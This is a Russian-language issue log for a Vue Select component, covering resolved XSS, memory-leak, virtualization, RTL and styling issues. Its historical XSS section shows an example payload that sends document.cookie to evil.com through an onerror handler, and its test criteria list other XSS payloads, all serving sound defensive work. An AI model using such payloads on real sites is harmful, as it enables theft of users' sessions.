---
title: Issues — Select
summary: Все issues закрыты (2026-05-11 wave + 2026-06-13 — Issue 3 compound API, Issue 9 RTL, Issue 4 inherited SSR/exports; 2026-07-02 — Issue 12 ms-[undefinedpx] guard; 2026-07-04 — B10 миграция на semantic-токен `surface`; 2026-09-06 — Issue 7 виртуализация списка опций, 2026-12-18 — Issue 13 hydration списка). Открытых позиций нет. Wave 4.3 keyboard (Home/End/typeahead) ✅ 2026-06-20.
updated: 2026-12-18
audit-checklist: 60-point + Configuration support + Dual-API gap
source: lib/select/
related-doc: ../components/select.md
---

# Issues — Select

## Сводка

| Severity | Count (open) | Categories                                                          |
| -------- | ------------ | ------------------------------------------------------------------- |
| critical | 0            | —                                                                   |
| high     | 0            | ~~H43 (virtualization)~~ ✅ resolved 2026-09-06                      |
| medium   | 0            | —                                                                   |
| low      | 0            | ~~B10 (colors → semantic tokens, deferred)~~ ✅ resolved 2026-07-04 |

> ✅ **Открытых позиций нет** (2026-12-18). Исправление hydration списка описано в Issue 13.

> **Wave 4.3 keyboard (✅ 2026-06-20):** в [keydownSelect](../../lib/select/Select.vue#L718) добавлены **Home/End** (`focusItemAt`) и **first-char typeahead** для `noQuery`-listbox (`typeaheadFocus`, APG-циклирование). Это roadmap-only пункт ([issues/README.md Wave 4.3](./README.md)) без numbered issue — **матрица severity не меняется**. См. [components/select.md §12](../components/select.md).

## ~~Issue 1: CRITICAL — XSS через `v-html` в `marker` и `noData`~~ ✅ resolved 2026-05-11

- **Категория:** C13 + security
- **Severity:** ~~**critical**~~
- **Где (was):** ~~[Select.vue:553, 562, 564]~~ — все три `v-html` сайта удалены.
- **Status:** ✅ resolved 2026-05-11

**Что сделано (2026-05-11):**

- `v-html="item?.marker"` (Select.vue:553) → scoped slot `#marker` с default-template, который рендерит `<mark>`-теги через `<template v-for>` + text-interpolation (без `v-html`). См. [Select.vue](../../lib/select/Select.vue) (slot `marker` в template, helper `splitByQuery` + `markerParts` в script).
- `v-html="noData"` (Select.vue:562, 564) → объединено в `#empty` slot с default text-node `<div>{{ noData }}</div>`.
- `dataList` computed больше **не** мутирует `item.marker` HTML-строкой — подсветка вычисляется на render-time через safe helper.
- ~~`IDataItem.marker?: string` помечен `@deprecated`; передача поля логируется через `console.warn` один раз на item (WeakSet guard).~~ → **поле снято из типа 2026-09-06 (решение R7)** вместе с предупреждением. Предупреждение, как выяснилось при снятии, не срабатывало никогда: `dataList` получает объекты, пересобранные computed'ом `dataSelect`, и поля `marker` в них нет по построению — код был мёртвым с момента появления маппинга. Данные не рендерятся как HTML ни при каких условиях, это и проверяет тест.
- Slots `marker` и `empty` объявлены в `SelectSlots` ([Select.d.ts](../../lib/select/Select.d.ts)) с типизированными scoped-props.

**Acceptance criteria:**

- [x] `<Select :data-select="[{ id: 1, value: 'X', marker: '<script>alert(1)</script>' }]">` — НЕ исполняет скрипт. Тест: `Select.test.ts` > `does not execute XSS payload from item.marker (legacy field is ignored)`.
- [x] Payload с `<img src=x onerror=...>` в `noData` — DOM не содержит `<img>`. Тест: `does not execute XSS payload from noData prop`.
- [x] Поиск/highlighting работает: substring matches рендерится в `<mark>`-тегах через safe-helper.
- [x] `#marker` scoped slot позволяет custom override без потери безопасности.

### Историческая запись (что было)

### Что найдено

```vue
<div v-if="isQuery && item?.marker" v-html="item?.marker" :class="classItemSelectValue" />
...
<div v-if="!dataList?.length" :class="classDataListNoData" v-html="noData" />
<div v-else :class="classNoData" v-html="noData" />
```

- `item?.marker` — приходит из `dataSelect` items (пользовательский data). Используется для подсветки совпадений при фильтрации.
- `noData` — пользовательский prop / option, текст при пустой выдаче.

Оба пробрасываются в DOM через `v-html` без санитизации.

### Почему это проблема

- Если `dataSelect` приходит из API (например, search-по-БД с user-controlled query), злоумышленник может закинуть запись с `marker: "<img src=x onerror=fetch('https://evil.com/?c='+document.cookie)>"`.
- `noData` менее опасен (статичный default), но если переопределён через `componentsOptions.Select.noData = userInput` — XSS.

### Что нужно сделать

**Опция A — slot вместо v-html (рекомендуется):**

1. В [Select.vue:1034](../../lib/select/Select.vue#L1034) заменить `v-html="item?.marker"` на:
   ```vue
   <slot name="marker" :item="item" :query="query" :class="classItemSelectValue">
     <span :class="classItemSelectValue">{{ item.marker || item[valueSelect] }}</span>
   </slot>
   ```
2. Marker-логика (highlighting matched substring) — переехать на template helper, который возвращает VNode с `<mark>` тегом, без HTML-строк.
3. Для `noData`:
   ```vue
   <slot name="empty">
     <div :class="classNoData">{{ noData }}</div>
   </slot>
   ```
   `noData: string` остаётся, но рендерится как text-node.

**Опция B — `dompurify` санитизация перед v-html.** Хуже DX, но если HTML-marker критичен — приемлемо.

4. Заменить text-highlight механизм: вместо string-сборки `<mark>` в `marker`, передавать в slot `query: string` и `text: string`, а пользовательский шаблон сам строит `<mark>`.
5. Type changes: убрать `marker?: string` из IDataItem (deprecate с warning).

### Acceptance criteria

- [ ] `<Select :data-select="[{ id: 1, value: 'X', marker: '<script>alert(1)</script>' }]">` — НЕ исполняет скрипт.
- [ ] Тест: payload с `<img src=x onerror=...>` в `marker` или `noData` — DOM не содержит `<img>`.
- [ ] Поиск/highlighting продолжает работать через slot или helper-функцию.

## ~~Issue 2: CRITICAL — Memory leak (ResizeObserver + keydown listeners без cleanup)~~ ✅ resolved 2026-05-11

- **Категория:** H41 (memory leaks)
- **Severity:** ~~**critical**~~
- **Где (was):** ~~[Select.vue:279-281, 284-292]~~ — `let resizeObserver` сохраняется в closure, `onBeforeUnmount` отключает observer и удаляет оба document keydown listener'а.
- **Status:** ✅ resolved 2026-05-11

**Что сделано (2026-05-11):**

- `new ResizeObserver(...)` теперь присваивается `let resizeObserver: ResizeObserver | undefined` в setup-scope (зеркалит [InputLayout pattern](../../lib/inputlayout/InputLayout.vue#L196-L237)).
- Добавлен `onBeforeUnmount` hook, который вызывает `resizeObserver?.disconnect()` + `document.removeEventListener("keydown", openSelectOnEnter)` + `document.removeEventListener("keydown", keydownSelect)`.
- `Select.initStyle()` дубликат в `onMounted` удалён — `Component.__hooks()` ([component/index.ts:79-84](../../lib/component/index.ts#L79-L84)) уже регистрирует через `vueOnMounted + onServerPrefetch`. Bonus: закрывает 1 пункт в [component-class.md Issue 1](./component-class.md) Wave 2.3 (progress 2/22 → 3/22).
- SSR-guard `if (isClient())` обернут вокруг `document.removeEventListener` вызовов.

**Acceptance criteria:**

- [x] `mount → focus → unmount` — keydown listener (`openSelectOnEnter`) удалён. Тест: `Select.test.ts` > `removes keydown listeners on unmount-while-focused`.
- [x] `mount → openSelect → unmount` — `ResizeObserver.disconnect()` вызван. Тест: `disconnects ResizeObserver on unmount`.
- [x] `onBeforeUnmount` существует и вызывает disconnect/removeEventListener.

### Историческая запись (что было)

### Что найдено

```ts
onMounted(() => {
  Select.initStyle()
  if (autoFocus.value) openSelect()
  new ResizeObserver(() => {
    if (isOpenList.value) selectListWindow.value?.updatePosition()
  }).observe(selectBody.value as HTMLElement)
})

watch(isFocus, (value) => {
  if (value) document.addEventListener("keydown", openSelectOnEnter)
  else document.removeEventListener("keydown", openSelectOnEnter)
})
watch(isOpenList, (value) => {
  if (value) document.addEventListener("keydown", keydownSelect)
  else document.removeEventListener("keydown", keydownSelect)
})
```

Проблемы:

1. `new ResizeObserver(...)` — instance создан, но не сохранён в ref → нельзя disconnect. **Утечка observer + closure**.
2. Если компонент unmount'ится в момент `isFocus === true` — listener `openSelectOnEnter` остаётся на `document` навсегда.
3. То же для `keydownSelect` если unmount во время `isOpenList === true`.
4. Нет `onBeforeUnmount` хука.

### Почему это проблема

- В SPA с динамической навигацией: открыли select → перешли на другую страницу через keyboard → старый listener на document продолжает реагировать на keydown.
- При множественных Select на странице → накапливаются observers, замедляют resize.
- Long-lived apps (CRM, dashboards) — постепенная деградация.

### Что нужно сделать

1. В [Select.vue:520](../../lib/select/Select.vue#L520) сохранить observer в ref:
   ```ts
   const resizeObserver = ref<ResizeObserver>()
   onMounted(() => {
     resizeObserver.value = new ResizeObserver(...)
     resizeObserver.value.observe(selectBody.value)
   })
   onBeforeUnmount(() => {
     resizeObserver.value?.disconnect()
     document.removeEventListener("keydown", openSelectOnEnter)
     document.removeEventListener("keydown", keydownSelect)
   })
   ```
2. Альтернативно — использовать VueUse `useResizeObserver(target, callback)` — auto-cleanup.
3. Тест:
   ```ts
   const wrapper = mount(Select, { props: { dataSelect: [{ id: 1, value: "a" }] }, attachTo: document.body })
   wrapper.find("input").trigger("focus")
   const beforeUnmount = document.querySelectorAll("*").length
   wrapper.unmount()
   // assert listeners removed (sniff via spy or check that triggering keydown after unmount doesn't crash)
   ```
4. Cross-cutting: проверить Calendar (тот же паттерн), FixWindow, Menu, Dialog — везде где есть document-listeners.

### Acceptance criteria

- [ ] Memory profiler в DevTools после mount/unmount × 100 раз — heap не растёт линейно.
- [ ] `onBeforeUnmount` существует и вызывает disconnect/removeEventListener.
- [ ] Unit-тест на listener cleanup.

## ~~Issue 3: Dual-API gap — нет compound `<Select><Option>` API~~ ✅ resolved 2026-06-13

- **Категория:** P (Dual-API)
- **Severity:** ~~high~~
- **Status:** ✅ resolved 2026-06-13

**Что сделано (2026-06-13):**

- Добавлены renderless-дети [SelectItem.vue](../../lib/select/SelectItem.vue) (props `value` required, `label?`, `disabled?`) и [SelectGroup.vue](../../lib/select/SelectGroup.vue) (props `label`/`title`) — зеркало [FormField](../../lib/form/FormField.vue)/[FormSection](../../lib/form/FormSection.vue).
- В [Select.vue](../../lib/select/Select.vue) — VNode-walk `slots.default()` в computed `compoundParsed` (helpers `compoundFlatten`/`isVNodeNamed`/`compoundChildren`, обработка Fragment/Comment/Text); `sourceData` computed подменяет `props.dataSelect` в `keySelect`/`valueSelect`/`dataSelect` пайплайне. **Schema-driven `dataSelect` выигрывает** (`schemaActive`), иначе — compound-опции.
- `renderRows` computed вставляет non-selectable group-headers (`[data-select-group]`, `role="presentation"`) между опциями; keyboard-nav таргетит `li[data-select-list-item]` (headers исключены). `disabled`-опции — `aria-disabled`, guard в `select()`, dimmed-класс.
- Runtime barrel [index.ts](../../lib/select/index.ts) (rollup-entry, зеркало form/table/menu); типы `SelectOptionProps`/`SelectGroupProps` + `declare class` + `GlobalComponents` в [Select.d.ts](../../lib/select/Select.d.ts). Naming: value-`SelectOption` сосуществует с options-типом `SelectOption` (разные namespace TS, companion pattern).
- Nuxt auto-import: `SelectOption`/`SelectGroup` добавлены в `FISHT_VUE_SUBCOMPONENTS` ([module/nuxt.ts](../../lib/module/nuxt.ts)). Build: `select` переключён на `index.ts`-entry в [rollup.config.js](../../lib/rollup.config.js) (`select.mjs` экспортирует default + named).
- Документация: [select.md §9.5 «Compound API»](../components/select.md).

**Acceptance criteria:**

- [x] Schema-driven `<Select :data-select=[...]>` работает без изменений (regression-тесты зелёные).
- [x] Compound `<Select><SelectOption value="a">A</SelectOption></Select>` рендерит 1 опцию. Тест: `Select.test.ts` > `renders options from compound <SelectOption> children`.
- [x] Mix `:data-select` + дети → schema выигрывает. Тест: `schema-driven dataSelect wins over compound children`.
- [x] Type-safe value: `<SelectOption :value="42">` → `modelValue === 42`. Тест: `infers value type — numeric value round-trips through modelValue`.
- [x] `disabled` опция не выбирается + `aria-disabled`. Тест: `disabled compound option is marked aria-disabled and is not selectable`.
- [x] `<SelectGroup>` рендерит header. Тест: `renders <SelectGroup> title header above its options`.

**Ограничение:** rich per-option контент (иконки) compound-API не рендерит — используй `#item` slot / schema-driven `:data-select`.

### Историческая запись (что было)

### Что найдено

API только schema-driven:

```vue
<Select
  :data-select="[
    { id: 1, value: 'A' },
    { id: 2, value: 'B' }
  ]"
  key-select="id"
  value-select="value" />
```

Custom rendering каждого option возможен только через единый slot `selectItem` для всего списка. Нет per-option конфигурации (disabled, group, custom icon, custom render per item) через template-уровень.

### Почему это проблема

- Industry-standard (PrimeVue, Element Plus, Naive UI) поддерживают оба API.
- Use-case: «3 статичных опции с разной иконкой и свойством disabled» — schema-driven вынуждает строить массив объектов с per-item override-полями, type-safety теряется.
- Compound API:
  ```vue
  <Select v-model="x">
    <SelectOption value="a" disabled><Icons type="ban" /> Locked</SelectOption>
    <SelectOption value="b">Free</SelectOption>
    <SelectGroup label="Premium">
      <SelectOption value="c">Premium A</SelectOption>
    </SelectGroup>
  </Select>
  ```

### Что нужно сделать

**Параллельный compound API без breaking change:**

1. Создать `lib/select/SelectOption.vue`:
   ```vue
   <script setup lang="ts">
     import { inject } from "vue"
     const ctx = inject(SELECT_CONTEXT)
     const props = defineProps<{ value: any; disabled?: boolean; label?: string }>()
     ctx?.registerOption({ value: props.value, disabled: props.disabled, label: props.label, slot: useSlots().default })
   </script>
   <template><!-- not rendered directly; rendered via parent context --></template>
   ```
2. Создать `lib/select/SelectGroup.vue` — `provide`-родитель для group label.
3. В `Select.vue` создать `provide(SELECT_CONTEXT, { registerOption, unregisterOption })`. При mount/update children собирают свои options в reactive Map.
4. Resolve-приоритет: если `dataSelect` prop передан — он выигрывает (legacy schema). Если children `<SelectOption>` есть — берутся они.
5. Type registration:
   ```ts
   // SelectContext.d.ts
   export interface SelectContext {
     registerOption(opt: SelectOptionDescriptor): void
     unregisterOption(value: any): void
   }
   export const SELECT_CONTEXT: InjectionKey<SelectContext>
   ```
6. Children walk при render — используем `useSlots()` + `Fragment` flattening для обработки conditional `<template v-if>`.
7. Документация: новый раздел в [Documentation/components/select.md](../components/select.md) §10.5 «Compound API».
8. Codemod (см. Issue 28 в [textarea.md](./textarea.md)): автозамена опционально.

### Acceptance criteria

- [ ] Schema-driven `<Select :data-select=[...]>` продолжает работать без изменений.
- [ ] Compound `<Select><SelectOption value="a">A</SelectOption></Select>` рендерит select с одной опцией.
- [ ] Можно смешивать (но schema выигрывает / документировано).
- [ ] Type-safe: `<SelectOption :value=42>` инфёрит value type.

## ~~Issue 4: SSR styles + sideEffects/exports map (cross-cutting)~~ ✅ resolved (inherited)

- **Категория:** C17, A2, A4, A5
- **Severity:** ~~high~~
- **Status:** ✅ resolved (inherited) — закрыт на уровне фреймворка, кода Select не требует.

**Почему inherited:**

- **C17 (SSR styles):** Select инстанцирует `new Component<"Select">()` → `Component.__hooks()` ([component/index.ts](../../lib/component/index.ts)) регистрирует `onServerPrefetch(() => initStyle())` + `onMounted` → стили попадают в `cssComponents` Map и инлайнятся Nuxt server-плагином до hydration. Дубль `initStyle()` в SFC убран ещё в Issue 2 (см. ниже).
- **A2 (sideEffects):** root `lib/package.json` → `"sideEffects": false`; build инжектит то же в `dist/select/package.json` (проверено: `dist/select/package.json` содержит `"sideEffects": false`).
- **A4/A5 (exports map + ESM-only):** root exports-map генерит `buildRootExports()` в [rollup.config.js](../../lib/rollup.config.js); `dist/package.json` содержит `"./select": { types, import, default }`. Переключение select на `index.ts`-entry (Issue 3) build-инфраструктурой обработано идентично form/table/menu — exports/sideEffects сохранены.

Канонический паттерн — [button.md Issue 1, Issue 8, Issue 9](./button.md).

## ~~Issue 5: Нет componentsStyle global fallback~~ ✅ resolved 2026-05-11

- **Категория:** L53
- **Severity:** ~~high~~
- **Status:** ✅ resolved 2026-05-11

`mode` computed в [Select.vue](../../lib/select/Select.vue) теперь резолвится по полной fallback chain: `props.mode ?? options?.mode ?? Select.componentsStyle() ?? "outlined"`. Зеркалит [Input.vue:62-64](../../lib/input/Input.vue#L62-L64) pattern. Тесты: `Select.test.ts` > `falls back to global componentsStyle when props.mode not provided` + `prop.mode wins over global componentsStyle`.

## ~~Issue 6: `unstyled: true` не обрабатывается~~ ✅ resolved 2026-05-11

- **Категория:** L53
- **Severity:** ~~high~~
- **Status:** ✅ resolved 2026-05-11 (cross-cutting fix в `lib/component/index.ts` — закрывает Issue 6 во всех 22 компонентах + [component-class.md Issue 6](./component-class.md))

`Component.setStyle()` теперь проверяет `this.__globalConfig?.config?.unstyled` и возвращает `""` если true — это отключает рендер Tailwind-классов во всех компонентах, использующих базовый класс. Тест: `Select.test.ts` > `respects unstyled: true via Component.setStyle guard`. Roadmap Wave 3.1 — done.

## ~~Issue 7: Нет виртуализации списка — лагает при >500 items~~ ✅ resolved 2026-09-06

- **Категория:** H43 (виртуализация)
- **Severity:** ~~high~~
- **Где (was):** рендер dropdown списка в [Select.vue](../../lib/select/Select.vue) (`renderRows` / `<TransitionGroup>`)
- **Status:** ✅ **resolved 2026-09-06.** Разблокирован был 2026-06-13 появлением dependency-free примитива; интеграция выполнена сейчас.

### Что сделано

Окно рендера считает headless-ядро [`useVirtualScroll`](../../lib/virtualscroller/useVirtualScroll.ts) — то же, на котором работает [VirtualScroller](../components/virtualscroller.md). Внешних зависимостей не добавилось: `@tanstack/vue-virtual` из исходного плана не понадобился.

Ядро подключено **безусловно, одной веткой кода** (решение R13). Пока опций не больше внутреннего порога (100), оно отдаёт полный диапазон `{0, n}` с нулевыми spacer'ами — разметка и поведение короткого списка не отличаются от довиртуальных ни одним узлом. Выше порога в DOM живёт только видимое окно плюс overscan, а место остального занимают два `li[data-select-virtual-pad]`.

Скролл-контейнером остался сам `[data-select-list]`, а не вложенный viewport примитива — иначе пришлось бы перекладывать sticky-поле поиска и градиентные оверлеи. Модель — fixed-size, шаг строки 44 px (`h-9` плюс схлопывающийся `mt-2`).

**Сопутствующие изменения, без которых окно было бы неверным:**

- **Keyboard-nav переписан на index-математику** (решение R17). Прежняя реализация адресовала опцию позицией узла в `querySelectorAll` — при включённом окне нужного узла в DOM может не быть вовсе, и `End` упёрся бы в отрисованный срез. Теперь индекс считается по `dataList`, а DOM трогается один раз, точечным `querySelector` по `data-index`.
- **Typeahead сопоставляет значение опции из `dataList`**, а не `textContent` узла — по той же причине.
- **GSAP-stagger выключен в windowed-режиме** (решение R18): появление строки там означает прокрутку окна, а не изменение данных. Короткие списки анимацию сохраняют.
- **`aria-setsize` / `aria-posinset` на каждой опции.** Без них скринридер объявил бы размер окна вместо реальной длины списка — прямая a11y-регрессия от виртуализации. Заодно список получил `role="listbox"`, опции — `role="option"` и `aria-selected`: **до этого захода ARIA-ролей у списка не было вовсе**.

### Сознательные ограничения

- **Со сгруппированными списками окно не включается** (решение R20). Заголовки групп имеют другую высоту, а модель fixed-size; сгруппированный список на тысячи позиций — вырожденный сценарий, ради которого не стоит вводить variable-height путь.
- **Порог наружу не выведен** (решение R19): prop'ов `virtual` / `virtualThreshold` нет. Это деталь производительности, а не контракт компонента. Инвариант держит тест — он падает, если такой prop появится в `Select.d.ts`.
- **Кастомный `#item` нестандартной высоты** на длинном списке рассинхронит spacer'ы. Зафиксировано в [components/select.md §18](../components/select.md#18-known-issues--limitations).

### Отличие от исходного плана

План предлагал prop `virtual?: boolean` (default `false`) либо `virtualThreshold`. Ни того, ни другого не сделано — по решению владельца порог остаётся внутренним, а ветка одна. Пункт про `@tanstack/vue-virtual` был снят ещё в 2026-06-13.

### Acceptance criteria

- [x] Длинный список рендерит окно, а не все элементы: [SelectVirtual.test.ts](../../lib/select/SelectVirtual.test.ts) — 500 опций, в DOM меньше 40.
- [x] Скролл сдвигает окно и корректирует spacer'ы (проверка высоты верхнего spacer'а против `data-index` первой отрисованной опции).
- [x] Короткий список остаётся побайтово прежним — spacer'ов нет, отрисованы все опции.
- [x] `End` находит последнюю опцию, которой не было в DOM.
- [x] Скринридеру объявляется полная длина списка (`aria-setsize`), а не размер окна.

### Что найдено

Все `dataList` items рендерятся в DOM одновременно. При `dataSelect` с >500 элементами:

- Скролл лагает.
- Initial open — задержка 200-500ms.
- Memory растёт (каждый item — несколько DOM узлов + reactive computed).

### Почему это проблема

- Use-case: select country (~250 элементов), select из CRM (~10000 contacts) — фактически невозможно использовать без custom virtualization.

### Что нужно сделать

1. Использовать **dependency-free** [`useVirtualScroll`](../../lib/virtualscroller/useVirtualScroll.ts) (НЕ внешнюю библиотеку — no-deps цель сохранена).
2. Добавить prop `virtual?: boolean` (default false для backward compat) или `virtualThreshold?: number` (default 100 — auto-enable если items.length > threshold).
3. При virtual mode: render только visible window + overscan-buffer; keyboard-nav на index-математику + `scrollToIndex`; отключить GSAP-stagger.
4. В [Documentation/components/select.md](../components/select.md): performance benchmark до/после.

### Acceptance criteria

- [ ] `<Select :data-select="thousand_items" virtual>` — first render <50ms.
- [ ] Скролл 60fps в Chrome DevTools profiler.

## ~~Issue 8: aria-live для search results отсутствует~~ ✅ resolved 2026-05-11

- **Категория:** E29.5 (announcements)
- **Severity:** ~~medium~~
- **Status:** ✅ resolved 2026-05-11

`<div data-select-aria-live class="sr-only" aria-live="polite" aria-atomic="true">{{ ariaResultsLabel }}</div>` рендерится внутри dropdown. `ariaResultsLabel` computed формирует строку через `Select.t("select.resultsCount" | "select.resultsCountOne" | "select.resultsCountNone")` с подстановкой `%d`. Новые locale-ключи добавлены в [TypesLocale.d.ts](../../lib/locale/TypesLocale.d.ts), [locales/en.ts](../../lib/locale/locales/en.ts) и [ru.ts](../../lib/locale/locales/ru.ts). Тест: `Select.test.ts` > `renders aria-live region with results count when query is active`.

## ~~Issue 9: RTL — left/right в `right-0`, `mr-2`, etc.~~ ✅ resolved 2026-06-13

- **Категория:** F31
- **Severity:** ~~medium~~
- **Status:** ✅ resolved 2026-06-13

**Что сделано (2026-06-13):** физические left/right Tailwind-классы в [Select.vue](../../lib/select/Select.vue) заменены на логические (авто-флип при `dir="rtl"`, зеркало [switch.md Issue 8](./switch.md) / [table.md](./table.md)):

- `iconCheck`: `left-0` → `start-0`, `pl-2` → `ps-2`.
- `classLiItem`: `pl-8 pr-4` → `ps-8 pe-4`.
- `classItemSelectValue`: добавлен `rtl:text-right` override (движок сохраняет `text-left` как LTR-default).
- maxVisible-badge: `pl-2` → `ps-2`; Funnel-иконка: `mr-1` → `me-1`.
- Динамический dropdown-оффсет: `ml-[${beforeWidth}px]` → `ms-[${beforeWidth}px]` (arbitrary logical margin — подтверждено `unoRules.ts` margin-rule поддерживает axis `s`/`e` + arbitrary).

Тесты: `Select.test.ts` > блок «Issue 9: RTL via logical Tailwind properties» (`ps-/pe-` вместо `pl-/pr-`, `start-0`/`ps-2` на check-иконке, `ms-[` вместо `ml-[`, `rtl:text-right`).

## ~~Issue 10: Локаль для filtering search query~~ ✅ resolved 2026-05-11

- **Категория:** F32
- **Severity:** ~~medium~~
- **Status:** ✅ resolved 2026-05-11

Фильтрация теперь использует `Intl.Collator(getActiveLocale() ?? "en", { sensitivity: "base", usage: "search" })` — diacritic-insensitive (немецкое `ü` matches `u`, французское `é` matches `e`) и case-insensitive. Helper `matchesQuery(itemValue, q)` — sliding-window substring match через `collator.compare`. Подсветка совпадений (`splitByQuery` → `markerParts`) использует тот же collator для согласованности с фильтром. Тест: `Select.test.ts` > `filters dataList through Intl.Collator (diacritic-insensitive)`.

## ~~Issue 11: prefers-reduced-motion + print + colors hardcode~~ ✅ resolved 2026-05-11 (motion + print), ✅ 2026-07-04 (B10 colors)

- **Категория:** E29.7, N59, B10
- **Severity:** ~~low~~
- **Status:** ✅ resolved 2026-05-11 (motion-safe + print). ✅ resolved 2026-07-04 (B10 — миграция на semantic-токен `surface`).

**Что сделано:**

- Все Tailwind `transition*` / `duration-*` классы в [Select.vue](../../lib/select/Select.vue) обёрнуты в `motion-safe:` префикс (CSS variant `@media (prefers-reduced-motion: no-preference)`). Зеркалит [Input.vue:87, 89, 98](../../lib/input/Input.vue#L87-L98) pattern.
- Корневой контейнер получил `print:bg-white print:text-black print:shadow-none`.
- `<transition-group>` в template (multiple-mode badges) использует `motion-safe:transition motion-safe:ease-in-out motion-safe:duration-300` (вместо безусловного `transition`).
- Inline `transition-colors duration-500` на Badge-компонентах в template заменены на `motion-safe:transition-colors motion-safe:duration-500`.
- Тест: `Select.test.ts` > `uses motion-safe: prefix on transition classes`.

**Что осталось открытым:**

- GSAP-анимация раскрытия списка не учитывает `prefers-reduced-motion` — потребует JS-проверки media query или Motion-One интеграцию. Wave 10.1 follow-up.

### B10 — hardcoded `gray-*`/`stone-*` → semantic-токен `surface` ✅ resolved 2026-07-04

**Историческая запись (что было, до 2026-07-04):** research 2026-06-13 фиксировала, что в `lib/theme/primitive.ts` semantic-токенов (`bg-background`/`text-muted-foreground`/`border-border`) не существовало — только примитивная палитра (22 цвета × 11 тонов) + динамический брендовый `theme-*`; «полная миграция» требовала сначала построить token-слой, cross-cutting изменение `lib/theme/`. Решение пользователя (2026-06-13) — отложить (Wave 9).

**Что изменилось:** эта предпосылка больше не верна. 2026-07-04 в `lib/theme/primitive.ts` добавлен 23-й именованный цвет **`surface`** (структурный semantic-слот, [primitive.ts:305-317](../../lib/theme/primitive.ts#L305-L317)) — дефолт является точной копией шкалы `gray`, переопределяемой через `updateSurfacePalette()` без правки самого файла. Цвет зарегистрирован в union `ColorName` ([Theme.d.ts:178](../../lib/theme/Theme.d.ts#L178)), поэтому `bg-surface-*`/`text-surface-*`/`border-surface-*`/`ring-surface-*`/`from-surface-*`/`via-surface-*` работают как любой другой именованный цвет движка — изменений в `unoRules.ts` не потребовалось.

**Что сделано в Select (2026-07-04):** все структурные `gray-*`/`stone-*` классы в [Select.vue](../../lib/select/Select.vue) переименованы в family `surface-*` с **той же числовой тональностью** (не value change, а family rename):

- Border дропдауна: `border-gray-300 dark:border-gray-600` (outlined) / `border-gray-300 dark:border-gray-700` (underlined) → `border-surface-300 dark:border-surface-600` / `border-surface-300 dark:border-surface-700` — [Select.vue:378, 380](../../lib/select/Select.vue#L378).
- Background дропдауна: `bg-stone-50 dark:bg-stone-950` (underlined) / `bg-stone-100 dark:bg-stone-900` (filled) → `bg-surface-50 dark:bg-surface-950` / `bg-surface-100 dark:bg-surface-900` — [Select.vue:380, 381](../../lib/select/Select.vue#L380).
- No-data текст (`classDataListNoData`/`classNoData`): `text-gray-500` → `text-surface-500` — [Select.vue:390-391](../../lib/select/Select.vue#L390-L391).
- Gradient-overlay (`classGradientSelectList`): `from-stone-50 dark:from-stone-950 via-stone-50 dark:via-stone-950` / `from-stone-100 dark:from-stone-900 via-stone-100 dark:via-stone-900` → `from-surface-*`/`via-surface-*` эквиваленты — [Select.vue:396-397](../../lib/select/Select.vue#L396-L397).
- Текст опции (`classLiItem`): `text-gray-900 dark:text-gray-100` → `text-surface-900 dark:text-surface-100` — [Select.vue:416](../../lib/select/Select.vue#L416).
- Sublabel опции (`classItemSelectValue`): `text-gray-600 dark:text-gray-300` → `text-surface-600 dark:text-surface-300` — [Select.vue:427](../../lib/select/Select.vue#L427).
- Group-header (`classGroupHeader`, Issue 3): `text-gray-500` → `text-surface-500` — [Select.vue:432](../../lib/select/Select.vue#L432).
- Search-input ring (`class-body` на вложенный `Input`): `ring-stone-200` (outlined/underlined) / `ring-stone-100` (filled) → `ring-surface-200`/`ring-surface-100` — [Select.vue:974-976](../../lib/select/Select.vue#L974-L976). **Не тронуто:** `dark:ring-black` (outlined) — литеральный специальный цвет `black`, не тон `stone`, вне скоупа этой миграции.
- Search-иконка: `text-gray-400 dark:text-gray-600` → `text-surface-400 dark:text-surface-600` — [Select.vue:981](../../lib/select/Select.vue#L981).

**Не тронуто намеренно (литеральные специальные цвета, не часть B10):** `bg-white dark:bg-black` (outlined mode background), `from-white dark:from-black via-white dark:via-black` (outlined gradient), `ring-black/5` (dropdown shadow-ring), `dark:ring-black` (search-ring в outlined mode).

**Vue-компонент `InputLayout.vue`** (вложенный через `Input`/`InputLayout` fallthrough) несёт собственные независимые `gray-*`/`stone-*`/`neutral-*`/`slate-*` классы на том же DOM-узле, что и Select-контролируемый `ring-surface-*` (class-fallthrough merge) — вне скоупа этой задачи (Select-only), потребует отдельного B10-прохода по `lib/inputlayout/`.

**Тест:** `Select.test.ts` > `describe("Select Component - B10 semantic surface tokens")` — 13 кейсов (border/background по режимам, no-data text, group-header, sublabel, search-icon, search-ring по режимам + regression на нетронутый `dark:ring-black`, gradient overlay). Плюс обновлены 3 pre-existing теста `applies correct styles for mode '...'` (assertions на новые `surface-*` строки).

## ~~Issue 12: `ms-[undefinedpx]` в class-body дропдауна до готовности layout~~ ✅ resolved 2026-07-02

- **Категория:** correctness (styling)
- **Severity:** ~~medium~~ → resolved
- **Где (was):** [Select.vue:950](../../lib/select/Select.vue#L950)

### Что найдено

`:class-body="['z-50', \`ms-[${layout?.beforeWidth}px]\`]"` интерполировал `undefined` на первом рендере (template ref `layout` ещё не привязан) → класс `ms-[undefinedpx]`. До fail-closed движка (uno-engine.md Issue 1) это генерировало `margin-inline-start: undefinedpx` в FixWindow-теге; после — класс дропался с dev-warn, т. е. offset дропдауна молча не применялся на первом рендере. Вскрыто sandbox-корпусным диффом волны 1 uno-движка.

### Что сделано

Guard по образцу [InputLayout.vue:131](../../lib/inputlayout/InputLayout.vue#L131): `layout?.beforeWidth != null ? ... : ""` — `undefined`/`null` отсекаются, `0` сохраняет `ms-[0px]` (контракт RTL-теста Issue 9). Regression-тест — [Select.test.ts](../../lib/select/Select.test.ts) («не рендерит ms-[undefinedpx] до готовности layout.beforeWidth»).

## ~~Issue 13: C15 — hydration списка опций в Nuxt~~ ✅ resolved 2026-12-18

При SSR из исходного SFC компилятор Vue обрабатывал тег `<TransitionGroup>` отдельно. Внутри `ul` оставались комментарии от `v-if` и границы фрагментов вложенного `v-for`. На клиенте `TransitionGroup` разворачивал фрагменты и отбрасывал комментарии. При одинаковых данных Vue ожидал `li` на месте служебного узла.

[Импорт под именем SelectListTransition](../../lib/select/Select.vue#L6-L8) заставляет SSR использовать Vue-компонент с той же обработкой дочерних узлов, что и на клиенте. [Список](../../lib/select/Select.vue#L984-L1061) сохраняет SSR, анимацию и виртуализацию.

